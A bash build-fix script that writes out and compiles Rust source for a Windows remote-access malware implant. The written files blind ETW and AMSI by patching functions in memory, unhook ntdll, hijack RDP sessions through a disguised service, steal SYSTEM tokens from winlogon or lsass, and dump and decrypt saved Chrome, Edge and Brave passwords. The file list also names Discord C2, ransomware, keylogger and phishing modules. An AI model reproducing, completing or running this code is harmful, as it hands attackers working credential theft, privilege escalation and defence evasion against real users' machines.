#!/bin/bash
set -e

echo "[*] Fixing all build errors..."

# ──────────────────────────────────────────────
# Fix 1: build.rs — keep it minimal for Linux cross-compile
# ──────────────────────────────────────────────
cat > build.rs << 'EOF'
fn main() {
    // Resource embedding only works when compiling ON Windows
    // On Linux cross-compile this is a no-op
}
EOF

echo "[+] build.rs fixed"

# ───��──────────────────────────────────────────
# Fix 2: src/utils/win32.rs — declare missing Security functions via extern
# ──────────────────────────────────────────────
cat > src/utils/win32.rs << 'WINEOF'
use windows_sys::Win32::Foundation::*;
use windows_sys::Win32::System::Registry::*;
use windows_sys::Win32::System::SystemInformation::GetSystemDirectoryW;
use windows_sys::Win32::System::Threading::GetCurrentProcess;

// These constants ARE exported by windows-sys 0.52
use windows_sys::Win32::Security::{
    LUID, LUID_AND_ATTRIBUTES, SE_PRIVILEGE_ENABLED,
    TOKEN_ADJUST_PRIVILEGES, TOKEN_ELEVATION, TOKEN_PRIVILEGES,
    TOKEN_QUERY, TokenElevation,
};

// These FUNCTIONS are missing from windows-sys 0.52 — declare manually
#[link(name = "advapi32")]
extern "system" {
    fn OpenProcessToken(
        ProcessHandle: HANDLE,
        DesiredAccess: u32,
        TokenHandle: *mut HANDLE,
    ) -> BOOL;

    fn GetTokenInformation(
        TokenHandle: HANDLE,
        TokenInformationClass: u32,
        TokenInformation: *mut std::ffi::c_void,
        TokenInformationLength: u32,
        ReturnLength: *mut u32,
    ) -> BOOL;

    fn AdjustTokenPrivileges(
        TokenHandle: HANDLE,
        DisableAllPrivileges: BOOL,
        NewState: *const TOKEN_PRIVILEGES,
        BufferLength: u32,
        PreviousState: *mut TOKEN_PRIVILEGES,
        ReturnLength: *mut u32,
    ) -> BOOL;

    fn LookupPrivilegeValueW(
        lpSystemName: *const u16,
        lpName: *const u16,
        lpLuid: *mut LUID,
    ) -> BOOL;
}

pub fn to_wstring(s: &str) -> Vec<u16> {
    s.encode_utf16().chain(std::iter::once(0)).collect()
}

pub fn get_machine_guid() -> String {
    unsafe {
        let mut key: HKEY = 0;
        let subkey = to_wstring("SOFTWARE\\Microsoft\\Cryptography");
        let val = to_wstring("MachineGuid");
        if RegOpenKeyExW(
            HKEY_LOCAL_MACHINE,
            subkey.as_ptr(),
            0,
            KEY_READ | KEY_WOW64_64KEY,
            &mut key,
        ) == 0
        {
            let mut buf = [0u16; 128];
            let mut len = (buf.len() * 2) as u32;
            let mut rtype = 0u32;
            if RegQueryValueExW(
                key,
                val.as_ptr(),
                std::ptr::null(),
                &mut rtype,
                buf.as_mut_ptr() as _,
                &mut len,
            ) == 0
            {
                RegCloseKey(key);
                return String::from_utf16_lossy(&buf[..len as usize / 2 - 1]);
            }
            RegCloseKey(key);
        }
    }
    "FALLBACK-GUID-0000".into()
}

pub fn get_system_dir() -> String {
    let mut buf = [0u16; 260];
    let len = unsafe { GetSystemDirectoryW(buf.as_mut_ptr(), 260) };
    String::from_utf16_lossy(&buf[..len as usize])
}

pub fn enable_privilege(name: &str) -> bool {
    unsafe {
        let mut token: HANDLE = 0;
        if OpenProcessToken(
            GetCurrentProcess(),
            TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY,
            &mut token,
        ) == 0
        {
            return false;
        }
        let name_w = to_wstring(name);
        let mut luid: LUID = std::mem::zeroed();
        if LookupPrivilegeValueW(std::ptr::null(), name_w.as_ptr(), &mut luid) == 0 {
            CloseHandle(token);
            return false;
        }
        let mut tp: TOKEN_PRIVILEGES = std::mem::zeroed();
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        let ok = AdjustTokenPrivileges(
            token,
            0,
            &tp,
            std::mem::size_of::<TOKEN_PRIVILEGES>() as u32,
            std::ptr::null_mut(),
            std::ptr::null_mut(),
        );
        CloseHandle(token);
        ok != 0
    }
}

pub fn is_elevated() -> bool {
    unsafe {
        let mut token: HANDLE = 0;
        if OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut token) == 0 {
            return false;
        }
        let mut elev = TOKEN_ELEVATION { TokenIsElevated: 0 };
        let mut sz = 0u32;
        GetTokenInformation(
            token,
            TokenElevation as u32,
            &mut elev as *mut _ as *mut std::ffi::c_void,
            std::mem::size_of_val(&elev) as u32,
            &mut sz,
        );
        CloseHandle(token);
        elev.TokenIsElevated != 0
    }
}

pub fn run_hidden(cmd: &str, args: &[&str]) -> Option<String> {
    use std::process::{Command, Stdio};
    let mut c = Command::new(cmd);
    c.args(args).stdout(Stdio::piped()).stderr(Stdio::piped());
    #[cfg(target_os = "windows")]
    {
        use std::os::windows::process::CommandExt;
        c.creation_flags(0x08000000);
    }
    let output = c.output().ok()?;
    Some(String::from_utf8_lossy(&output.stdout).to_string())
}

pub fn run_powershell(script: &str) -> bool {
    use std::process::{Command, Stdio};
    let mut c = Command::new("powershell.exe");
    c.args([
        "-NoProfile",
        "-NonInteractive",
        "-WindowStyle",
        "Hidden",
        "-ExecutionPolicy",
        "Bypass",
        "-Command",
        script,
    ])
    .stdout(Stdio::null())
    .stderr(Stdio::null());
    #[cfg(target_os = "windows")]
    {
        use std::os::windows::process::CommandExt;
        c.creation_flags(0x08000000);
    }
    c.status().map(|s| s.success()).unwrap_or(false)
}
WINEOF

echo "[+] src/utils/win32.rs fixed"

# ──────────────────────────────────────────────
# Fix 3: src/stealth/layered_syscall.rs — raw extern for VEH + manual struct access
# ──────────────────────────────────────────────
cat > src/stealth/layered_syscall.rs << 'VEHEOF'
use std::ffi::c_void;

// AddVectoredExceptionHandler is missing from windows-sys 0.52
#[link(name = "kernel32")]
extern "system" {
    fn AddVectoredExceptionHandler(
        first: u32,
        handler: Option<unsafe extern "system" fn(*mut c_void) -> i32>,
    ) -> *mut c_void;
    fn RemoveVectoredExceptionHandler(handle: *mut c_void) -> u32;
}

const EXCEPTION_SINGLE_STEP: u32 = 0x80000004;
const EXCEPTION_CONTINUE_EXECUTION: i32 = -1;
const EXCEPTION_CONTINUE_SEARCH: i32 = 0;

// x86_64 CONTEXT offsets for debug registers
const CTX_DR0_OFFSET: usize = 0x048;
const CTX_DR7_OFFSET: usize = 0x070;

static mut VEH_HANDLE: *mut c_void = std::ptr::null_mut();

pub fn install_veh() {
    unsafe {
        VEH_HANDLE = AddVectoredExceptionHandler(1, Some(veh_handler));
    }
}

#[allow(dead_code)]
pub fn remove_veh() {
    unsafe {
        if !VEH_HANDLE.is_null() {
            RemoveVectoredExceptionHandler(VEH_HANDLE);
            VEH_HANDLE = std::ptr::null_mut();
        }
    }
}

/// VEH handler receives *mut EXCEPTION_POINTERS.
/// EXCEPTION_POINTERS layout:
///   [0..8]  = *mut EXCEPTION_RECORD
///   [8..16] = *mut CONTEXT
/// EXCEPTION_RECORD first field (offset 0) = ExceptionCode (u32)
/// CONTEXT.Dr0 = offset 0x048, CONTEXT.Dr7 = offset 0x070 (x86_64)
unsafe extern "system" fn veh_handler(info: *mut c_void) -> i32 {
    let ptrs = info as *const [*mut u8; 2];
    let record_ptr = (*ptrs)[0];
    let context_ptr = (*ptrs)[1];

    if record_ptr.is_null() {
        return EXCEPTION_CONTINUE_SEARCH;
    }

    let exception_code = *(record_ptr as *const u32);

    if exception_code == EXCEPTION_SINGLE_STEP {
        if !context_ptr.is_null() {
            // Clear Dr0
            let dr0 = context_ptr.add(CTX_DR0_OFFSET) as *mut u64;
            *dr0 = 0;
            // Clear Dr7 bit 0 (disable local breakpoint 0)
            let dr7 = context_ptr.add(CTX_DR7_OFFSET) as *mut u64;
            *dr7 &= !1u64;
        }
        return EXCEPTION_CONTINUE_EXECUTION;
    }

    EXCEPTION_CONTINUE_SEARCH
}
VEHEOF

echo "[+] src/stealth/layered_syscall.rs fixed"

# ──────────────────────────────────────────────
# Fix 4: src/stealth/etw_hook.rs — fix MEMORY_MAPPED_VIEW_ADDRESS usage
# ──────────────────────────────────────────────
cat > src/stealth/etw_hook.rs << 'ETWEOF'
use windows_sys::Win32::Foundation::*;
use windows_sys::Win32::Storage::FileSystem::*;
use windows_sys::Win32::System::LibraryLoader::*;
use windows_sys::Win32::System::Memory::*;

pub fn blind_etw() -> bool {
    let targets: &[&[u8]] = &[
        b"EtwEventWrite\0",
        b"EtwEventWriteFull\0",
        b"EtwEventWriteEx\0",
        b"NtTraceEvent\0",
    ];
    unsafe {
        let ntdll = GetModuleHandleA(b"ntdll.dll\0".as_ptr());
        if ntdll == 0 {
            return false;
        }
        let mut ok = false;
        for t in targets {
            if let Some(a) = GetProcAddress(ntdll, t.as_ptr()) {
                if patch_ret_zero(a as *mut u8) {
                    ok = true;
                }
            }
        }
        ok
    }
}

pub fn blind_amsi() -> bool {
    unsafe {
        let amsi = LoadLibraryA(b"amsi.dll\0".as_ptr());
        if amsi == 0 {
            return false;
        }
        if let Some(a) = GetProcAddress(amsi, b"AmsiScanBuffer\0".as_ptr()) {
            return patch_amsi(a as *mut u8);
        }
        false
    }
}

pub fn unhook_ntdll() -> bool {
    unsafe {
        let sys = crate::utils::win32::get_system_dir();
        let path = format!("{}\\ntdll.dll\0", sys);

        let file = CreateFileA(
            path.as_ptr(),
            0x80000000, // GENERIC_READ
            1,          // FILE_SHARE_READ
            std::ptr::null(),
            3, // OPEN_EXISTING
            0,
            0,
        );
        if file == INVALID_HANDLE_VALUE {
            return false;
        }

        let mapping = CreateFileMappingA(
            file,
            std::ptr::null(),
            2, // PAGE_READONLY
            0,
            0,
            std::ptr::null(),
        );
        if mapping == 0 {
            CloseHandle(file);
            return false;
        }

        let view = MapViewOfFile(
            mapping,
            4, // FILE_MAP_READ
            0,
            0,
            0,
        );

        // In windows-sys 0.52, MapViewOfFile returns MEMORY_MAPPED_VIEW_ADDRESS
        // which has a .Value field that is *mut c_void
        if view.Value.is_null() {
            CloseHandle(mapping);
            CloseHandle(file);
            return false;
        }

        let loaded = GetModuleHandleA(b"ntdll.dll\0".as_ptr()) as *mut u8;
        let e_lfanew = *(loaded.add(0x3C) as *const i32) as usize;
        let nt = loaded.add(e_lfanew);
        let sec_count = *(nt.add(6) as *const u16) as usize;
        let opt_sz = *(nt.add(20) as *const u16) as usize;
        let first_sec = nt.add(24 + opt_sz);

        for i in 0..sec_count {
            let sec = first_sec.add(i * 40);
            let name = std::slice::from_raw_parts(sec, 5);
            if name == b".text" {
                let vsz = *(sec.add(8) as *const u32) as usize;
                let va = *(sec.add(12) as *const u32) as usize;
                let raw = *(sec.add(20) as *const u32) as usize;
                let dst = loaded.add(va);
                let src = (view.Value as *const u8).add(raw);
                let mut old = 0u32;
                VirtualProtect(dst as _, vsz, PAGE_EXECUTE_READWRITE, &mut old);
                std::ptr::copy_nonoverlapping(src, dst, vsz);
                VirtualProtect(dst as _, vsz, old, &mut old);
                break;
            }
        }

        UnmapViewOfFile(view);
        CloseHandle(mapping);
        CloseHandle(file);
        true
    }
}

unsafe fn patch_ret_zero(addr: *mut u8) -> bool {
    let patch: [u8; 3] = [0x31, 0xC0, 0xC3]; // xor eax,eax; ret
    let mut old = 0u32;
    if VirtualProtect(addr as _, 3, PAGE_EXECUTE_READWRITE, &mut old) == 0 {
        return false;
    }
    std::ptr::copy_nonoverlapping(patch.as_ptr(), addr, 3);
    VirtualProtect(addr as _, 3, old, &mut old);
    true
}

unsafe fn patch_amsi(addr: *mut u8) -> bool {
    // mov eax, 0x80070057 (E_INVALIDARG); ret
    let patch: [u8; 6] = [0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3];
    let mut old = 0u32;
    if VirtualProtect(addr as _, 6, PAGE_EXECUTE_READWRITE, &mut old) == 0 {
        return false;
    }
    std::ptr::copy_nonoverlapping(patch.as_ptr(), addr, 6);
    VirtualProtect(addr as _, 6, old, &mut old);
    true
}
ETWEOF

echo "[+] src/stealth/etw_hook.rs fixed"

# ──────────────────────────────────────────────
# Fix 5: src/lateral/session_hijack.rs — declare ProcessIdToSessionId
# ──────────────────────────────────────────────
cat > src/lateral/session_hijack.rs << 'SESSEOF'
use crate::utils::win32;

// Missing from windows-sys 0.52
#[link(name = "kernel32")]
extern "system" {
    fn ProcessIdToSessionId(dwProcessId: u32, pSessionId: *mut u32) -> i32;
}

#[allow(dead_code)]
pub fn list_sessions() -> String {
    win32::run_hidden("query", &["session"])
        .unwrap_or_else(|| "Failed to query sessions".into())
}

pub fn hijack_rdp_session(target_session_id: u32) -> bool {
    if !win32::is_elevated() {
        return false;
    }
    let our_session = get_current_session_id();
    let svc = "WinUpdateSvc";
    let cmd = format!(
        "cmd.exe /c tscon {} /dest:{}",
        target_session_id, our_session
    );

    let _ = win32::run_hidden(
        "sc",
        &[
            "create",
            svc,
            &format!("binpath= {}", cmd),
            "type=",
            "own",
            "start=",
            "demand",
        ],
    );
    let result = win32::run_hidden("sc", &["start", svc]);
    std::thread::sleep(std::time::Duration::from_secs(2));
    let _ = win32::run_hidden("sc", &["delete", svc]);
    result.is_some()
}

fn get_current_session_id() -> u32 {
    unsafe {
        let mut sid = 0u32;
        ProcessIdToSessionId(std::process::id(), &mut sid);
        sid
    }
}
SESSEOF

echo "[+] src/lateral/session_hijack.rs fixed"

# ──────────────────────────────────────────────
# Fix 6: src/elevation/token_manipulation.rs — declare missing Security functions
# ──────────────────────────────────────────────
cat > src/elevation/token_manipulation.rs << 'TOKEOF'
use windows_sys::Win32::Foundation::*;
use windows_sys::Win32::System::Threading::*;

// Security constants (these ARE exported by windows-sys 0.52)
use windows_sys::Win32::Security::{
    TOKEN_ALL_ACCESS, TOKEN_DUPLICATE, TOKEN_QUERY,
};

// These FUNCTIONS are missing — declare manually
#[link(name = "advapi32")]
extern "system" {
    fn OpenProcessToken(
        ProcessHandle: HANDLE,
        DesiredAccess: u32,
        TokenHandle: *mut HANDLE,
    ) -> BOOL;

    fn DuplicateTokenEx(
        hExistingToken: HANDLE,
        dwDesiredAccess: u32,
        lpTokenAttributes: *const std::ffi::c_void,
        ImpersonationLevel: i32,
        TokenType: i32,
        phNewToken: *mut HANDLE,
    ) -> BOOL;

    fn ImpersonateLoggedOnUser(hToken: HANDLE) -> BOOL;

    fn RevertToSelf() -> BOOL;
}

// Impersonation level and token type constants
const SECURITY_IMPERSONATION: i32 = 2;
const TOKEN_TYPE_IMPERSONATION: i32 = 2;

pub fn steal_token(target_pid: u32) -> bool {
    unsafe {
        crate::utils::win32::enable_privilege("SeDebugPrivilege");
        crate::utils::win32::enable_privilege("SeImpersonatePrivilege");

        let process = OpenProcess(PROCESS_QUERY_INFORMATION, 0, target_pid);
        if process == 0 {
            return false;
        }

        let mut token: HANDLE = 0;
        if OpenProcessToken(process, TOKEN_DUPLICATE | TOKEN_QUERY, &mut token) == 0 {
            CloseHandle(process);
            return false;
        }

        let mut dup: HANDLE = 0;
        let ok = DuplicateTokenEx(
            token,
            TOKEN_ALL_ACCESS,
            std::ptr::null(),
            SECURITY_IMPERSONATION,
            TOKEN_TYPE_IMPERSONATION,
            &mut dup,
        );
        CloseHandle(token);
        CloseHandle(process);

        if ok == 0 || dup == 0 {
            return false;
        }
        let result = ImpersonateLoggedOnUser(dup) != 0;
        if !result {
            CloseHandle(dup);
        }
        result
    }
}

pub fn escalate_to_system() -> bool {
    if let Some(pid) = crate::utils::process::find_pid("winlogon.exe") {
        if steal_token(pid) {
            return true;
        }
    }
    if let Some(pid) = crate::utils::process::find_pid("lsass.exe") {
        if steal_token(pid) {
            return true;
        }
    }
    false
}

#[allow(dead_code)]
pub fn revert() -> bool {
    unsafe { RevertToSelf() != 0 }
}
TOKEOF

echo "[+] src/elevation/token_manipulation.rs fixed"

# ──────────────────────────────────────────────
# Fix 7: src/payload/browser_dump.rs — fix LocalFree type + CryptUnprotectData
# ──────────────────────────────────────────────
cat > src/payload/browser_dump.rs << 'BROWEOF'
use serde::Serialize;

#[derive(Serialize, Clone)]
pub struct BrowserCred {
    pub browser: String,
    pub url: String,
    pub user: String,
    pub pass: String,
}

pub fn dump_all_credentials() -> Vec<BrowserCred> {
    let mut all = Vec::new();
    let local = std::env::var("LOCALAPPDATA").unwrap_or_default();

    let browsers: &[(&str, &str)] = &[
        ("Chrome", "Google\\Chrome\\User Data"),
        ("Edge", "Microsoft\\Edge\\User Data"),
        ("Brave", "BraveSoftware\\Brave-Browser\\User Data"),
    ];

    for (name, rel) in browsers {
        let base = format!("{}\\{}", local, rel);
        if std::path::Path::new(&base).exists() {
            if let Ok(mut c) = dump_chromium(name, &base) {
                all.append(&mut c);
            }
        }
    }
    all
}

fn dump_chromium(
    browser: &str,
    user_data: &str,
) -> Result<Vec<BrowserCred>, Box<dyn std::error::Error>> {
    let mut creds = Vec::new();

    let ls = format!("{}\\Local State", user_data);
    let master_key = get_master_key(&ls)?;

    let db_src = format!("{}\\Default\\Login Data", user_data);
    let db_tmp = format!(
        "{}\\~{}_logins.db",
        std::env::var("TEMP").unwrap_or_default(),
        browser
    );
    std::fs::copy(&db_src, &db_tmp)?;

    let script = format!(
        r#"
try {{
    Add-Type -AssemblyName System.Data.SQLite -ErrorAction Stop
    $c = New-Object System.Data.SQLite.SQLiteConnection("Data Source={}")
    $c.Open()
    $q = $c.CreateCommand()
    $q.CommandText = "SELECT origin_url, username_value, hex(password_value) FROM logins"
    $r = $q.ExecuteReader()
    while($r.Read()) {{ Write-Output "$($r[0])|$($r[1])|$($r[2])" }}
    $c.Close()
}} catch {{ Write-Output "DBERROR" }}
"#,
        db_tmp.replace('\'', "''")
    );

    if let Some(output) = crate::utils::win32::run_hidden(
        "powershell",
        &["-NoProfile", "-Command", &script],
    ) {
        for line in output.lines() {
            if line == "DBERROR" {
                continue;
            }
            let parts: Vec<&str> = line.splitn(3, '|').collect();
            if parts.len() == 3 {
                let url = parts[0].to_string();
                let user = parts[1].to_string();
                let enc = hex_decode(parts[2]);
                let pass = decrypt_password(&enc, &master_key);
                creds.push(BrowserCred {
                    browser: browser.into(),
                    url,
                    user,
                    pass,
                });
            }
        }
    }

    let _ = std::fs::remove_file(&db_tmp);
    Ok(creds)
}

fn get_master_key(
    local_state: &str,
) -> Result<Vec<u8>, Box<dyn std::error::Error>> {
    let content = std::fs::read_to_string(local_state)?;
    let json: serde_json::Value = serde_json::from_str(&content)?;
    let key_b64 = json["os_crypt"]["encrypted_key"]
        .as_str()
        .ok_or("no key")?;
    use base64::Engine;
    let raw = base64::engine::general_purpose::STANDARD.decode(key_b64)?;
    let dpapi_blob = &raw[5..]; // Remove "DPAPI" prefix
    dpapi_decrypt(dpapi_blob)
}

fn decrypt_password(enc: &[u8], master_key: &[u8]) -> String {
    if enc.len() > 15 && (enc.starts_with(b"v10") || enc.starts_with(b"v11")) {
        let nonce = &enc[3..15];
        let ct = &enc[15..];
        use aes_gcm::aead::{Aead, KeyInit};
        use aes_gcm::{Aes256Gcm, Key, Nonce};
        let key = Key::<Aes256Gcm>::from_slice(master_key);
        let cipher = Aes256Gcm::new(key);
        cipher
            .decrypt(Nonce::from_slice(nonce), ct)
            .ok()
            .and_then(|p| String::from_utf8(p).ok())
            .unwrap_or_default()
    } else {
        dpapi_decrypt(enc)
            .map(|b| String::from_utf8_lossy(&b).to_string())
            .unwrap_or_default()
    }
}

fn dpapi_decrypt(data: &[u8]) -> Result<Vec<u8>, Box<dyn std::error::Error>> {
    // Declare DPAPI structs and function manually to avoid type mismatches
    #[repr(C)]
    struct CryptBlob {
        cb_data: u32,
        pb_data: *mut u8,
    }

    #[link(name = "crypt32")]
    extern "system" {
        fn CryptUnprotectData(
            pDataIn: *const CryptBlob,
            ppszDataDescr: *mut *mut u16,
            pOptionalEntropy: *const CryptBlob,
            pvReserved: *const std::ffi::c_void,
            pPromptStruct: *const std::ffi::c_void,
            dwFlags: u32,
            pDataOut: *mut CryptBlob,
        ) -> i32;
    }

    #[link(name = "kernel32")]
    extern "system" {
        fn LocalFree(hMem: *mut std::ffi::c_void) -> *mut std::ffi::c_void;
    }

    unsafe {
        let input = CryptBlob {
            cb_data: data.len() as u32,
            pb_data: data.as_ptr() as *mut u8,
        };
        let mut output = CryptBlob {
            cb_data: 0,
            pb_data: std::ptr::null_mut(),
        };

        if CryptUnprotectData(
            &input,
            std::ptr::null_mut(),
            std::ptr::null(),
            std::ptr::null(),
            std::ptr::null(),
            0,
            &mut output,
        ) == 0
        {
            return Err("DPAPI failed".into());
        }

        let result =
            std::slice::from_raw_parts(output.pb_data, output.cb_data as usize).to_vec();

        LocalFree(output.pb_data as *mut std::ffi::c_void);

        Ok(result)
    }
}

fn hex_decode(hex: &str) -> Vec<u8> {
    let hex = hex.trim();
    (0..hex.len())
        .step_by(2)
        .filter_map(|i| hex.get(i..i + 2).and_then(|s| u8::from_str_radix(s, 16).ok()))
        .collect()
}
BROWEOF

echo "[+] src/payload/browser_dump.rs fixed"

# ──────────────────────────────────────────────
# Verify all files exist
# ──────────────────────────────────────────────
echo ""
echo "=== Verifying file structure ==="
EXPECTED=(
    "src/main.rs"
    "src/config.rs"
    "src/c2/mod.rs"
    "src/c2/discord.rs"
    "src/stealth/mod.rs"
    "src/stealth/layered_syscall.rs"
    "src/stealth/etw_hook.rs"
    "src/stealth/acl_blocking.rs"
    "src/elevation/mod.rs"
    "src/elevation/uiaccess_abuse.rs"
    "src/elevation/token_manipulation.rs"
    "src/lateral/mod.rs"
    "src/lateral/session_hijack.rs"
    "src/lateral/tool_transfer.rs"
    "src/lateral/wmi_exec.rs"
    "src/persistence/mod.rs"
    "src/persistence/ntuser_man.rs"
    "src/delivery/mod.rs"
    "src/delivery/toast_phishing.rs"
    "src/execution/mod.rs"
    "src/execution/vulkan_proxy.rs"
    "src/payload/mod.rs"
    "src/payload/infostealer.rs"
    "src/payload/keylogger.rs"
    "src/payload/browser_dump.rs"
    "src/payload/credential_harvest.rs"
    "src/payload/ransomware.rs"
    "src/payload/screenshot.rs"
    "src/utils/mod.rs"
    "src/utils/crypto.rs"
    "src/utils/anti_analysis.rs"
    "src/utils/process.rs"
    "src/utils/win32.rs"
    "Cargo.toml"
    "build.rs"
)

ALL_OK=true
for f in "${EXPECTED[@]}"; do
    if [ -f "$f" ]; then
        echo "  [OK] $f"
    else
        echo "  [MISSING] $f"
        ALL_OK=false
    fi
done

echo ""
if $ALL_OK; then
    echo "=== All files present. Building... ==="
    echo ""
    cargo build --release --target x86_64-pc-windows-gnu 2>&1
else
    echo "=== Some files missing. Run setup.sh first, then fix.sh ==="
fi
